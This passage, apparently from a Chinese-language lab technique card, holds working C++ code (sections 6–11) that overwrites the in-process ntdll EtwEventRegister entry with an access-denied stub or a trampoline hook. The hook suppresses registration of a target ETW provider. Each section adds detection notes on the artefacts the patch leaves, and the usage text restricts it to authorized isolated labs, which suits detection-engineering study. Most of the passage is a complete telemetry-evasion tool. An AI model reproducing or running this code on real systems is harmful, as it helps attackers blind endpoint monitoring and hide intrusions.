// decodeX64：计算入口指令长度；只接受常见序言指令，控制转移与相对寻址一律 ok=false。
InsnInfo decodeX64(const BYTE* p, size_t avail) {
    InsnInfo r;
    size_t pos = 0;
    bool rexW = false;
    bool p66 = false;
    // 跳过旧式前缀与 REX 前的重复前缀，记录 0x66 与 REX.W
    for (;;) {
        if (pos >= avail) return r;
        BYTE b = p[pos];
        if (b == 0x66) { p66 = true; ++pos; continue; }
        if (b == 0x67 || b == 0xF2 || b == 0xF3 || b == 0x2E || b == 0x36 || b == 0x3E ||
            b == 0x26 || b == 0x64 || b == 0x65) { ++pos; continue; }
        break;
    }
    if (pos < avail && (p[pos] & 0xF0) == 0x40) {
        rexW = (p[pos] & 0x08) != 0;
        ++pos;
    }
    if (pos >= avail) return r;
    BYTE op = p[pos++];
    auto done = [&](bool ok) -> InsnInfo {
        r.ok = ok && pos <= avail;
        r.len = pos;
        return r;
    };

    // 单字节寄存器 push/pop、nop、int3：长度 1
    if ((op >= 0x50 && op <= 0x57) || op == 0x90 || op == 0xCC) return done(true);
    switch (op) {
        // 常见 ModRM 无立即数指令（mov/lea/add/sub/xor/cmp/test/xchg/移位/间接组）
        case 0x88: case 0x89: case 0x8A: case 0x8B: case 0x8D:
        case 0x01: case 0x03: case 0x09: case 0x0B: case 0x21: case 0x23:
        case 0x29: case 0x2B: case 0x31: case 0x33: case 0x39: case 0x3B:
        case 0x84: case 0x85: case 0x86: case 0x87: case 0xD1: case 0xD3: case 0xFF:
            return done(advanceModRm(p, avail, pos));
        // ModRM + imm8（83 /0 ib、C0/C1 shift、C6 mov byte）
        case 0x83: case 0xC0: case 0xC1: case 0xC6:
            if (!advanceModRm(p, avail, pos)) return done(false);
            if (pos + 1 > avail) return done(false);
            pos += 1;
            return done(true);
        // ModRM + imm32（81、C7；有 0x66 时按 imm16）
        case 0x81: case 0xC7: {
            if (!advanceModRm(p, avail, pos)) return done(false);
            size_t imm = p66 ? 2 : 4;
            if (pos + imm > avail) return done(false);
            pos += imm;
            return done(true);
        }
        case 0x68: {
            size_t imm = p66 ? 2 : 4;
            if (pos + imm > avail) return done(false);
            pos += imm;
            return done(true);
        }
        case 0x6A:
            if (pos + 1 > avail) return done(false);
            pos += 1;
            return done(true);
        // B0–B7：mov r8, imm8
        case 0xB0: case 0xB1: case 0xB2: case 0xB3:
        case 0xB4: case 0xB5: case 0xB6: case 0xB7:
            if (pos + 1 > avail) return done(false);
            pos += 1;
            return done(true);
        case 0x0F: {
            // 两字节操作码：只接受常见 ModRM 类，jcc rel32 与未知操作码拒绝
            if (pos >= avail) return done(false);
            BYTE op2 = p[pos++];
            if (op2 >= 0x80 && op2 <= 0x8F) return done(false);
            if ((op2 >= 0x40 && op2 <= 0x4F) || op2 == 0x1F || op2 == 0x10 || op2 == 0x11 ||
                op2 == 0x28 || op2 == 0x29 || op2 == 0x6F || op2 == 0x7F || op2 == 0xAF ||
                op2 == 0xB6 || op2 == 0xB7 || op2 == 0xBE || op2 == 0xBF)
                return done(advanceModRm(p, avail, pos));
            return done(false);
        }
        default:
            break;
    }
    // B8–BF：mov r32/r64, imm；REX.W 时 imm64，0x66 时 imm16
    if (op >= 0xB8 && op <= 0xBF) {
        size_t imm = rexW ? 8 : (p66 ? 2 : 4);
        if (pos + imm > avail) return done(false);
        pos += imm;
        return done(true);
    }
    return done(false);  // 含 ret/jmp/call 等控制转移，拒绝复制
}

// writeAbsJump：写 12 字节 48 B8 <target> FF E0（mov rax, target; jmp rax）。
void writeAbsJump(BYTE* dst, void* target) {
    dst[0] = 0x48;
    dst[1] = 0xB8;
    uintptr_t v = reinterpret_cast<uintptr_t>(target);
    std::memcpy(dst + 2, &v, 8);
    dst[10] = 0xFF;
    dst[11] = 0xE0;
}

// Trampoline：trampoline 页、入口待写跳转与入口原始字节副本。
struct Trampoline {
    void* page = nullptr;                          // VirtualAlloc 分配的 RWX 页
    void* stub = nullptr;                          // 可调用原函数的 trampoline 入口
    size_t patchLen = 0;                           // 入口被覆写的完整指令总字节数（≥12）
    BYTE origBytes[kMaxPrologueCopy] = {};         // 入口原字节，用于恢复
    BYTE hookJump[kJumpStubLen] = {};              // 写入入口的 12 字节绝对跳转
};

// buildTrampoline：复制完整指令到 RWX 页并追加回跳；不可解码、超长或分配失败按 D02 抛出。
Trampoline buildTrampoline(void* entry, void* hookAddr) {
    const BYTE* p = reinterpret_cast<const BYTE*>(entry);
    Trampoline t;
    size_t copied = 0;
    // 逐条解码直到覆盖至少 12 字节，保证不切断入口指令
    while (copied < kJumpStubLen) {
        if (copied >= kMaxPrologueCopy) throw CardError(3, "E_VERIFY", "EtwEventRegister prologue exceeds copy limit");
        InsnInfo in = decodeX64(p + copied, kMaxPrologueCopy - copied);
        if (!in.ok || in.len == 0)
            throw CardError(3, "E_VERIFY", "EtwEventRegister prologue has undecodable or relative instruction");
        copied += in.len;
    }
    if (copied > kMaxPrologueCopy) throw CardError(3, "E_VERIFY", "EtwEventRegister prologue copy overflow");
    t.patchLen = copied;
    std::memcpy(t.origBytes, p, copied);

    // RWX 页同时承载 trampoline 与回跳；仅本进程内短暂存在，卸载时 VirtualFree 释放
    BYTE* page = reinterpret_cast<BYTE*>(VirtualAlloc(nullptr, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE));
    if (!page) {
        DWORD e = GetLastError();
        bool perm = (e == ERROR_ACCESS_DENIED || e == ERROR_NOACCESS);
        throw CardError(perm ? 4 : 2, perm ? "E_PERM" : "E_INTERNAL",
                        "VirtualAlloc(trampoline) failed: " + winErrText(e));
    }
    std::memcpy(page, t.origBytes, copied);
    // 执行完复制的序言指令后跳回原函数第 N 字节继续执行
    void* backTarget = const_cast<BYTE*>(p + copied);
    writeAbsJump(page + copied, backTarget);
    FlushInstructionCache(GetCurrentProcess(), page, copied + kJumpStubLen);

    t.page = page;
    t.stub = page;
    // 入口跳转目标为钩子回调（与 EtwEventRegister 同签名的普通函数）
    writeAbsJump(t.hookJump, hookAddr);
    return t;
}
```

条件：见卡头前提；仅 `trampoline-filter` 模式调用；`EtwEventRegister` 入口前若干条指令须属于解码器支持集合、不含 RIP 相对寻址与相对跳转/调用；trampoline 页需可分配可执行内存。
检测/噪声：进程内新增一块 `PAGE_EXECUTE_READWRITE` 匿名私有内存（`VirtualAlloc`），大小 4 KiB，写入复制序言与 12 字节跳转；入口前 12 字节被改写为 `48 B8 <8 字节地址> FF E0`，跨视角导出字节比对可见；不支持序言时不写任何内存直接退出 3。

### 7. 钩子回调与 provider 注册/写入助手

本段实现 `trampoline-filter` 模式的钩子函数 `HookEtwEventRegister` 与三个调用助手：`callRegister` 每次先把句柄清零再经指定入口（原函数或已补丁入口）调用注册；`callWrite` 用 16 字节 `LabEventDescriptor` 调 `EtwEventWrite` 并返回原始状态码；`callUnregister` 仅在句柄非 0 时调用 `EtwEventUnregister`。钩子内只调用 trampoline 原函数与注销函数并更新原子计数，不分配内存、不写日志，避免在注册热路径上重入或阻塞。

```cpp
// EtwEventRegister返回值篡改.cpp 第 7/11 段：钩子回调与 provider 注册/写入助手
// HookEtwEventRegister：trampoline-filter 模式入口跳转目标，签名与 EtwEventRegister 一致。
// 先经 g_pfnOrigStub 调原函数取得 RegHandle；命中 g_targetGuid 且句柄非 0 时调用
// EtwEventUnregister 并把调用方 RegHandle 清零；未命中或失败原样放行并返回原状态。
ULONG NTAPI HookEtwEventRegister(const GUID* ProviderId, PVOID EnableCallback, PVOID CallbackContext, PULONG64 RegHandle) {
    g_hookCalls.fetch_add(1, std::memory_order_relaxed);
    // 原函数 trampoline 未就绪时拒绝，避免经空指针调用；该分支只应在安装竞态出现
    if (!g_pfnOrigStub) return ERROR_ACCESS_DENIED;
    // 调用原函数：trampoline 执行被覆盖的序言指令后跳回入口后的原指令继续执行
    ULONG status = g_pfnOrigStub(ProviderId, EnableCallback, CallbackContext, RegHandle);
    g_hookLastStatus.store(status, std::memory_order_relaxed);
    // 仅原函数成功、句柄非 0、ProviderId 存在且命中目标 GUID 时执行注销与清零
    if (status == ERROR_SUCCESS && RegHandle && *RegHandle != 0 && ProviderId && sameGuid(*ProviderId, g_targetGuid)) {
        if (g_pfnOrigUnregister) g_pfnOrigUnregister(*RegHandle);  // 注销刚取得的注册句柄
        *RegHandle = 0;                                            // 调用方拿到 0 句柄，后续写入无效
        g_hookMatched.fetch_add(1, std::memory_order_relaxed);
    } else {
        g_hookPassed.fetch_add(1, std::memory_order_relaxed);      // 非目标 provider 放行，句柄保持原值
    }
    return status;
}

// callRegister：把句柄局部变量清零后，经给定入口调用 EventRegister，返回原始状态码。
ULONG callRegister(PVOID entry, const GUID& g, PULONG64 handle) {
    *handle = 0;  // 预先清零，避免 6 字节 deny 桩不写 RegHandle 时读到未初始化值
    PFN_EtwEventRegister fn = reinterpret_cast<PFN_EtwEventRegister>(entry);
    return fn(&g, nullptr, nullptr, handle);
}

// callWrite：用固定 16 字节事件描述符调用 EtwEventWrite，不传用户数据，返回原始状态码。
ULONG callWrite(ULONG64 handle, UCHAR level, ULONGLONG keyword) {
    LabEventDescriptor d{};
    d.Id = 1;
    d.Version = 0;
    d.Channel = 0;
    d.Level = level;
    d.Opcode = 0;
    d.Task = 0;
    d.Keyword = keyword;
    return g_pfnOrigWrite(handle, &d, 0, nullptr);
}

// callUnregister：仅对非 0 句柄调用 EtwEventUnregister；0 句柄按文档语义无效果，直接返回 0。
ULONG callUnregister(ULONG64 handle) {
    if (handle == 0 || !g_pfnOrigUnregister) return 0;
    return g_pfnOrigUnregister(handle);
}
```

条件：见卡头前提；钩子只在 `trampoline-filter` 模式安装期间可能被任意线程调用；`g_pfnOrigStub` 与 `g_targetGuid` 在安装前设置，卸载时先恢复入口再清空；`callWrite` 的 Level/Keyword 为固定示意值，外部会话过滤应覆盖它们。
检测/噪声：`trampoline-filter` 模式会产生一次针对目标 GUID 的成功注册后立即注销（`EventRegister` 成功但返回句柄被清零、随后出现对应 `EventUnregister`），未匹配注册照常；deny 模式下目标注册返回 `ERROR_ACCESS_DENIED` 且无对应成功注册。钩子内无日志与内存分配，不新增独立可观测事件。

### 8. 入口字节写入、补丁安装与回滚守卫

本段把入口改动封装为可回滚操作：`writeCodeBytes` 用 `VirtualProtect` 把入口页临时改为 `PAGE_EXECUTE_READWRITE`、写入字节、`FlushInstructionCache` 并按旧保护还原；`applyPatch` 按模式写 6 字节拒绝桩或 12 字节 trampoline 跳转并保留原始字节与 trampoline 页；`restorePatch` 写回原字节、释放 trampoline 并记日志；`PatchGuard` 析构时在未正常恢复的情况下执行回滚。权限类失败归 `E_PERM`（4），其它系统错误归 `E_INTERNAL`（2）。

```cpp
// EtwEventRegister返回值篡改.cpp 第 8/11 段：入口字节写入、补丁安装与回滚守卫
// writeCodeBytes：改保护 → 写入口字节 → 刷指令缓存 → 按旧保护还原；返回 0 成功，否则为 Win32 错误码。
DWORD writeCodeBytes(void* addr, const BYTE* data, size_t len) {
    MEMORY_BASIC_INFORMATION mbi{};
    if (VirtualQuery(addr, &mbi, sizeof(mbi)) == 0) return GetLastError();
    if (mbi.State != MEM_COMMIT) return ERROR_INVALID_ADDRESS;  // 未提交页直接拒绝
    DWORD oldProt = 0;
    // PAGE_EXECUTE_READWRITE 仅覆盖写入窗口；写完立即按 oldProt 还原
    if (!VirtualProtect(addr, len, PAGE_EXECUTE_READWRITE, &oldProt)) return GetLastError();
    std::memcpy(addr, data, len);
    FlushInstructionCache(GetCurrentProcess(), addr, len);
    DWORD tmp = 0;
    if (!VirtualProtect(addr, len, oldProt, &tmp)) return GetLastError();  // 还原失败也需返回错误
    return 0;
}

// PatchState：记录已安装补丁的入口、被覆盖字节与原字节，以及 filter 模式的 trampoline。
struct PatchState {
    bool active = false;                  // 当前是否存在尚未恢复的入口改写
    bool trampolineMode = false;          // 是否为 trampoline-filter 模式
    void* entry = nullptr;                // EtwEventRegister 入口地址
    size_t len = 0;                       // 被覆盖字节数（deny 为 6，filter 为 ≥12）
    BYTE orig[kMaxPrologueCopy] = {};     // 入口原始字节，用于恢复
    Trampoline tramp;                     // filter 模式的 trampoline 页与跳转字节
};

// restorePatch：写回原入口字节并释放 trampoline；成功返回 true，失败记 patch.rollback_failed 并返回 false。
bool restorePatch(PatchState& ps, const char* eventName) {
    if (!ps.active) return true;  // 未安装或已恢复，避免重复写回
    DWORD e = writeCodeBytes(ps.entry, ps.orig, ps.len);
    if (e != 0) {
        bool perm = (e == ERROR_ACCESS_DENIED || e == ERROR_NOACCESS);
        emitLog(LogLevel::Error, "patch.rollback_failed", perm ? 4 : 2,
                "failed to restore EtwEventRegister entry: " + winErrText(e));
        return false;
    }
    ps.active = false;
    // 恢复入口后再释放 trampoline 页，避免仍有调用落向已释放内存
    if (ps.tramp.page) {
        VirtualFree(ps.tramp.page, 0, MEM_RELEASE);
        ps.tramp.page = nullptr;
    }
    if (ps.trampolineMode) g_pfnOrigStub = nullptr;
    emitLog(LogLevel::Info, eventName, 0, "EtwEventRegister entry restored", nullptr, static_cast<long long>(ps.len));
    return true;
}

// PatchGuard：作用域守卫；正常路径调用方先 restorePatch 并置 dismissed，异常路径析构时尝试回滚。
struct PatchGuard {
    PatchState* ps = nullptr;
    bool dismissed = false;
    ~PatchGuard() {
        if (ps && ps->active && !dismissed) restorePatch(*ps, "patch.rollback");
    }
};

// applyPatch：按模式安装入口改写；拒绝桩字节已存在、trampoline 构造失败或写入失败均不留下半成品。
void applyPatch(PatchState& ps, PatchMode mode, const ResolvedApi& api) {
    ps.entry = api.entryRegister;
    if (mode == PatchMode::Deny) {
        // 入口已是 6 字节拒绝桩则拒绝继续，避免在未知上层再叠加补丁
        if (std::memcmp(api.entryRegister, kDenyStub, kDenyStubLen) == 0)
            throw CardError(3, "E_VERIFY", "EtwEventRegister entry already equals deny stub");
        ps.len = kDenyStubLen;
        std::memcpy(ps.orig, api.entryRegister, ps.len);
        emitLog(LogLevel::Debug, "patch.protect", 0, "set entry page PAGE_EXECUTE_READWRITE then restore baseline");
        DWORD e = writeCodeBytes(ps.entry, kDenyStub, kDenyStubLen);
        if (e != 0) {
            bool perm = (e == ERROR_ACCESS_DENIED || e == ERROR_NOACCESS);
            throw CardError(perm ? 4 : 2, perm ? "E_PERM" : "E_INTERNAL",
                            "deny patch write failed: " + winErrText(e));
        }
        ps.active = true;
        ps.trampolineMode = false;
        emitLog(LogLevel::Info, "patch.applied", 0,
                "deny stub applied: mov eax, ERROR_ACCESS_DENIED; ret", nullptr, static_cast<long long>(ps.len));
    } else {
        // 先构造 trampoline 与 12 字节跳转，再写入口；构造失败时不碰入口页
        ps.tramp = buildTrampoline(api.entryRegister, reinterpret_cast<void*>(&HookEtwEventRegister));
        g_pfnOrigStub = reinterpret_cast<PFN_EtwEventRegister>(ps.tramp.stub);
        ps.len = ps.tramp.patchLen;
        std::memcpy(ps.orig, ps.tramp.origBytes, ps.len);
        DWORD e = writeCodeBytes(ps.entry, ps.tramp.hookJump, kJumpStubLen);
        if (e != 0) {
            // 写入失败时释放刚分配的 trampoline 并清空全局入口，保持入口原样
            VirtualFree(ps.tramp.page, 0, MEM_RELEASE);
            ps.tramp.page = nullptr;
            g_pfnOrigStub = nullptr;
            bool perm = (e == ERROR_ACCESS_DENIED || e == ERROR_NOACCESS);
            throw CardError(perm ? 4 : 2, perm ? "E_PERM" : "E_INTERNAL",
                            "filter hook write failed: " + winErrText(e));
        }
        ps.active = true;
        ps.trampolineMode = true;
        emitLog(LogLevel::Info, "patch.applied", 0, "trampoline-filter hook installed (12-byte absolute jump)",
                nullptr, static_cast<long long>(kJumpStubLen));
    }
}
```

条件：见卡头前提；入口页需可被 `VirtualProtect` 临时提升为 `PAGE_EXECUTE_READWRITE` 并还原；`PatchGuard` 必须覆盖 `applyPatch` 之后的全部步骤；`restorePatch` 只在入口恢复成功后释放 trampoline。
检测/噪声：安装与恢复各产生一次入口页保护翻转（可被 `VirtualQuery` 高频采样或 ETW-TI `NtProtectVirtualMemory` 事件捕获，字段随构建变化）；入口字节在补丁期间为 `B8 05 00 00 00 C3` 或 `48 B8 <8 字节地址> FF E0`；`filter` 模式另有 4 KiB RWX 私有页；恢复失败时记 `patch.rollback_failed` 并保留 `E_PERM`/`E_INTERNAL` 分类。

### 9. 触发序列：基线、补丁后、已注册对照与恢复后验证

本段按清单行串起完整对照：补丁前用原入口注册目标 provider 并写出基线事件、保留句柄 `preHandle`；安装补丁并可选取 `--hold-ms` 窗口；补丁后先用 `preHandle` 写入（证明补丁前已注册的 provider 不受影响）；再用已补丁入口新注册目标 provider（`deny` 记 `trigger.deny_register`，`filter` 记 `trigger.filter_result` 并对照未匹配 GUID 的 `trigger.filter_pass`），对返回句柄尝试 `EventWrite` 记 `trigger.post_write`；注销 `preHandle`；恢复入口并释放 trampoline；最后再用恢复后的入口注册目标 provider 验证入口复原（`trigger.after_restore`）并注销。

```cpp
// EtwEventRegister返回值篡改.cpp 第 9/11 段：触发序列：基线、补丁后、已注册对照与恢复后验证
// runTriggers：执行整卡对照流程；任何预期失败按 D02 抛出，由 PatchGuard 兜底回滚入口。
void runTriggers(const ResolvedApi& api, const Config& cfg) {
    PatchState ps;
    // 步骤 1：补丁前注册目标 Provider，保留句柄跨补丁使用（模拟「provider 在补丁前已注册」）
    ULONG64 preHandle = 0;
    ULONG preStatus = callRegister(api.entryRegister, cfg.providerGuid, &preHandle);
    emitLog(preStatus == ERROR_SUCCESS && preHandle != 0 ? LogLevel::Info : LogLevel::Error,
            "provider.baseline_registered", preStatus == ERROR_SUCCESS && preHandle != 0 ? 0 : 3,
            "target provider registered before patch status=" + hexU32(preStatus) +
                " handle_nonzero=" + (preHandle != 0 ? "1" : "0"));
    if (preStatus != ERROR_SUCCESS || preHandle == 0)
        throw CardError(3, "E_VERIFY", "baseline EventRegister failed before any patch");
    ULONG baseWrite = callWrite(preHandle, 2, 1);
    emitLog(LogLevel::Info, "trigger.baseline_write", 0, "baseline EventWrite status=" + hexU32(baseWrite));

    // 安装补丁：applyPatch 之后的任何异常都会由 PatchGuard 析构尝试恢复入口
    PatchGuard guard;
    guard.ps = &ps;
    applyPatch(ps, cfg.mode, api);

    // 可选保持窗口：让外部隔离靶场自建 ETW 会话在补丁态挂上采集器并对照事件断档
    if (cfg.holdMs > 0) {
        emitLog(LogLevel::Info, "patch.hold", 0, "holding patched entry for " + std::to_string(cfg.holdMs) + " ms");
        Sleep(cfg.holdMs);
    }

    // 步骤 2：用补丁前取得的 preHandle 写入，验证只拦注册、不拦写入的失败分支
    ULONG preWrite = callWrite(preHandle, 2, 1);
    emitLog(LogLevel::Info, "trigger.pre_registered_write", 0,
            "pre-registered handle EventWrite after patch status=" + hexU32(preWrite));

    // 步骤 3：补丁后新注册目标 Provider；句柄变量置 0 后传入，观察拒绝桩/钩子的实际结果
    ULONG64 h = 0;
    ULONG st = callRegister(api.entryRegister, cfg.providerGuid, &h);
    ULONG postWrite = callWrite(h, 2, 1);
    if (cfg.mode == PatchMode::Deny) {
        bool expected = (st != ERROR_SUCCESS && h == 0);
        emitLog(expected ? LogLevel::Info : LogLevel::Warn, "trigger.deny_register", expected ? 0 : 3,
                "post-patch register status=" + hexU32(st) + " handle_zero=" + (h == 0 ? "1" : "0"));
    } else {
        // 过滤模式：hook 拿到句柄后立即注销并清零，期望返回 0 且 handle_zero=1
        bool expected = (h == 0);
        emitLog(expected ? LogLevel::Info : LogLevel::Warn, "trigger.filter_result", expected ? 0 : 3,
                "post-patch filtered register status=" + hexU32(st) + " handle_zero=" + (h == 0 ? "1" : "0"));
        // 对照：未命中目标 GUID 的 Provider 应被放行，取得非 0 句柄并能写入
        GUID other{};
        if (!guidFromString(kOtherProviderGuid, other))
            throw CardError(3, "E_VERIFY", "built-in control provider GUID is invalid");
        ULONG64 ho = 0;
        ULONG so = callRegister(api.entryRegister, other, &ho);
        ULONG wo = callWrite(ho, 2, 1);
        bool passOk = (so == ERROR_SUCCESS && ho != 0);
        emitLog(passOk ? LogLevel::Info : LogLevel::Warn, "trigger.filter_pass", passOk ? 0 : 3,
                "unmatched provider register status=" + hexU32(so) + " handle_nonzero=" + (ho != 0 ? "1" : "0") +
                    " write=" + hexU32(wo));
        if (ho != 0) callUnregister(ho);  // 立即注销对照句柄，避免进程内多留注册
    }
    // 记录补丁后句柄的写入结果：仅记录原始状态码，不把它作为唯一判据
    emitLog(LogLevel::Info, "trigger.post_write", 0,
            "post-patch EventWrite with returned handle status=" + hexU32(postWrite) +
                " handle_valid=" + (h != 0 ? "1" : "0"));

    // 步骤 4：注销补丁前句柄；EtwEventUnregister 未被改写，句柄有效即应成功
    ULONG ur = callUnregister(preHandle);
    emitLog(ur == ERROR_SUCCESS ? LogLevel::Info : LogLevel::Warn, "provider.unregistered", ur == ERROR_SUCCESS ? 0 : 3,
            "pre-registered handle unregistered status=" + hexU32(ur));

    // 过滤模式在恢复前记录钩子计数，便于核对命中/放行次数
    if (cfg.mode == PatchMode::TrampolineFilter) {
        emitLog(LogLevel::Info, "hook.counters", 0,
                "hook calls=" + std::to_string(g_hookCalls.load()) + " matched=" + std::to_string(g_hookMatched.load()) +
                    " passed=" + std::to_string(g_hookPassed.load()) +
                    " last_status=" + hexU32(g_hookLastStatus.load()));
    }

    // 步骤 5：恢复入口并释放 trampoline；成功后才豁免守卫，失败则抛出并保留守卫兜底
    bool restored = restorePatch(ps, "patch.restored");
    if (!restored) throw CardError(4, "E_PERM", "restore EtwEventRegister entry failed");
    guard.dismissed = true;

    // 步骤 6：恢复后再注册目标 Provider，验证入口复原；已过滤句柄仍需重启宿主才会重新注册
    ULONG64 h2 = 0;
    ULONG s2 = callRegister(api.entryRegister, cfg.providerGuid, &h2);
    if (s2 == ERROR_SUCCESS && h2 != 0) {
        ULONG w4 = callWrite(h2, 2, 1);
        emitLog(LogLevel::Info, "trigger.after_restore", 0,
                "post-restore register ok write=" + hexU32(w4));
        callUnregister(h2);
        emitLog(LogLevel::Info, "provider.unregistered", 0, "post-restore handle unregistered");
    } else {
        emitLog(LogLevel::Warn, "trigger.after_restore", 3,
                "post-restore register status=" + hexU32(s2) + " handle_zero=" + (h2 == 0 ? "1" : "0"));
        throw CardError(3, "E_VERIFY", "EventRegister still failing after entry restore");
    }
}
```

条件：见卡头前提；补丁前目标 provider 注册必须成功，否则退出 3 且未改入口；`--hold-ms` 范围为 0–60000；`EtwEventUnregister`/`EtwEventWrite` 未被改写；仅使用占位符与隔离测试 GUID，外部采集器可另建 ETW 会话采集本进程事件。
检测/噪声：进程内可见基线成功注册与注销、补丁后目标注册被拒或成功注册后立刻注销且句柄被清零、未匹配对照 provider 正常注册写入注销、`preHandle` 跨补丁仍能写入；恢复后再次出现正常注册/写入/注销；`EventWrite` 的原始返回码随 Windows 构建变化，示例日志中的状态码不作为判据。

### 10. 主流程编排、只读自检与用法输出

本段给出 `runSelftest`、`printUsage` 与 `run`：`--help` 打印用法与边界说明后返回 0；`run` 按四层合并配置、设置日志级别并输出 `config.loaded`；`--selftest` 只输出配置摘要与 `selftest.begin`/`selftest.ok` 日志后返回 0，不解析 `ntdll`、不写内存、不注册 provider；正式路径拒绝非 x64 构建、设置目标 GUID、解析 `ntdll` 导出并调用 `runTriggers`，全部成功后输出 `flow.ok` 返回 0。失败以 `CardError` 抛出由 `main` 映射退出码。

```cpp
// EtwEventRegister返回值篡改.cpp 第 10/11 段：主流程编排、只读自检与用法输出
// runSelftest：只读分支；输出最终模式、GUID、保持毫秒与是否加载 JSON，不执行任何补丁或注册。
void runSelftest(const Config& cfg) {
    emitLog(LogLevel::Debug, "selftest.begin", 0,
            "selftest: no ntdll resolve, no allocation, no provider registration, no memory write");
    std::printf("selftest ok: mode=%s provider_guid=%s hold_ms=%lu json_loaded=%d no_patch=1\n", modeName(cfg.mode),
                cfg.providerGuidText.c_str(), static_cast<unsigned long>(cfg.holdMs), cfg.jsonLoaded ? 1 : 0);
    std::fflush(stdout);
    emitLog(LogLevel::Info, "selftest.ok", 0, "selftest ok");
}

// printUsage：打印命令行选项与隔离靶场边界说明；--help 路径直接返回 0，不读取配置文件。
void printUsage() {
    std::fputs(
        "用法: EtwEventRegister返回值篡改.exe [选项]\n"
        "  --config <file>          可选 JSON 配置（默认 ./cskf.json，也可用 CSKF_CONFIG）\n"
        "  --log-level <level>      DEBUG|INFO|WARN|ERROR（默认 INFO）\n"
        "  --patch-mode <mode>      deny|trampoline-filter（默认 deny）\n"
        "  --provider-guid <guid>   trampoline-filter 匹配的测试 Provider GUID（8-4-4-4-12）\n"
        "  --hold-ms <ms>           补丁保持窗口 0-60000，默认 0，供外部采集器观察\n"
        "  --selftest               只读配置与计划输出，不改内存、不注册 provider\n"
        "  --help                   显示本帮助\n"
        "仅限已授权隔离靶场/自有进程使用；不跨进程、不改磁盘 ntdll.dll、不操作 ETW 会话。\n",
        stdout);
    std::fflush(stdout);
}

// run：整卡主流程；返回值 0 表示成功或只读自检成功，失败以 CardError 抛出由 main 映射退出码。
int run(int argc, char** argv) {
    RawOptions raw = parseArgs(argc, argv);
    if (raw.help) {
        printUsage();  // --help 不解析配置、不加载 ntdll、不改内存
        return 0;
    }
    Config cfg = loadConfig(raw);
    g_logLevel = cfg.logLevel;  // 合并后的日志级别立即生效
    emitLog(LogLevel::Info, "config.loaded", 0,
            "config loaded: log_level=" + std::string(logLevelName(cfg.logLevel)) + " patch_mode=" + modeName(cfg.mode) +
                " provider=" + cfg.providerGuidText + " hold_ms=" + std::to_string(cfg.holdMs) +
                " json_loaded=" + (cfg.jsonLoaded ? "1" : "0") + " selftest=" + (cfg.selftest ? "1" : "0"));
    if (cfg.selftest) {
        runSelftest(cfg);  // 只读分支：不解析 ntdll、不分配内存、不注册 provider
        return 0;
    }
#ifndef _WIN64
    // 12 字节绝对跳转与 6 字节拒绝桩只适用于 x64，32 位构建在改动任何内存前拒绝
    throw CardError(3, "E_VERIFY", "x64 build required");
#endif
    g_targetGuid = cfg.providerGuid;  // 过滤器匹配的 GUID，安装钩子前写入全局
    ResolvedApi api = resolveNtdllApi();
    runTriggers(api, cfg);
    emitLog(LogLevel::Info, "flow.ok", 0, "EtwEventRegister suppression demo finished; entry restored");
    return 0;
}
```

条件：见卡头前提；`--help` 不读取配置文件；`--selftest` 在任何 `GetModuleHandleW`/`GetProcAddress`/`VirtualAlloc`/`VirtualProtect` 或注册调用之前返回；正式运行要求 x64 且进程内已加载 System32 的 `ntdll.dll`；`run` 首次触碰内存发生在 `runTriggers` 的补丁安装阶段。
检测/噪声：`config.loaded` 与 `flow.ok` 为自产日志；无网络与磁盘写入；非 x64 构建在安装任何补丁前退出 3；`--help`/`--selftest` 不产生入口改写、页保护变化、trampoline 分配或 provider 注册，仅 `--selftest` 输出一行 `stdout` 摘要并在 DEBUG 下记 `selftest.begin`。

### 11. main 入口与异常兜底

本段为程序入口：调用 `run` 并分层捕获 `CardError`、`std::exception` 与未知异常，统一向 `stderr` 写 `fatal` 日志并返回 D02 退出码 0–4；不输出异常中的敏感内容，不把内部异常映射成成功。

```cpp
// EtwEventRegister返回值篡改.cpp 第 11/11 段：main 入口与异常兜底
// main：调用 run；CardError 原样透传退出码与「短码: 详情」，标准异常与未知异常统一归 E_INTERNAL(2)。
// 返回值：0 成功/只读路径，1 参数或导出缺失，2 内部错误，3 校验失败，4 权限不足。
int main(int argc, char** argv) {
    try {
        return run(argc, argv);  // 业务逻辑集中在 run，main 只负责统一日志与退出码
    } catch (const CardError& e) {
        // 受控错误按 CardError 自带退出码与短码写 fatal 日志
        emitLog(LogLevel::Error, "fatal", e.code, "aborted", (std::string(e.shortCode) + ": " + e.detail).c_str());
        return e.code;
    } catch (const std::exception& e) {
        // 未预期标准异常按 E_INTERNAL(2) 兜底；此时 PatchGuard 已随栈展开完成回滚尝试
        emitLog(LogLevel::Error, "fatal", 2, "aborted: unexpected exception", e.what());
        return 2;
    } catch (...) {
        // 未知异常不泄漏异常内容，同样按 E_INTERNAL(2) 兜底
        emitLog(LogLevel::Error, "fatal", 2, "aborted: unknown exception");
        return 2;
    }
}
```

条件：见卡头前提；`main` 不解析参数、不改内存；`CardError` 由各阶段抛出，`PatchGuard` 的析构在建栈展开时先于 `main` 的 `catch` 执行，保证入口回滚先于日志输出。
检测/噪声：成功路径无 `fatal`；异常路径按 `CardError` 的退出码输出 `fatal` 日志，`err` 含短码与简短原因，不写目标字节之外的内存、绝对地址、凭据或密钥；`fatal` 日志本身不改变系统状态。

## 预期行为与失败分支

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法与边界说明，不读取配置文件、不加载 ntdll | 0 | `E_OK` |
| `--selftest` | 四层配置合并与校验后输出 `selftest ok: mode=... no_patch=1`；不解析导出、不分配内存、不改入口、不注册 provider | 0 | `E_OK`（`selftest.begin`/`selftest.ok`） |
| `deny` 正常流程 | 基线注册与写入 → 入口写 6 字节拒绝桩 → `preHandle` 写入成功 → 新注册返回 `ERROR_ACCESS_DENIED`、句柄为 0、写入尝试无效果 → 注销 `preHandle` → 恢复入口 → 再次注册与写入成功并注销 | 0 | `E_OK`（`provider.baseline_registered`/`trigger.baseline_write`/`patch.applied`/`trigger.pre_registered_write`/`trigger.deny_register`/`trigger.post_write`/`patch.restored`/`trigger.after_restore`/`flow.ok`） |
| `trampoline-filter` 正常流程 | 构造 trampoline 并写 12 字节跳转 → 目标 GUID 新注册成功取得句柄后立即 `EtwEventUnregister` 并清零 → 未匹配对照 GUID 正常取得句柄并写入 → 记录钩子计数 → 恢复入口、释放 trampoline → 恢复后注册成功 | 0 | `E_OK`（`patch.applied`/`trigger.filter_result`/`trigger.filter_pass`/`hook.counters`/`patch.restored`/`trigger.after_restore`/`flow.ok`） |
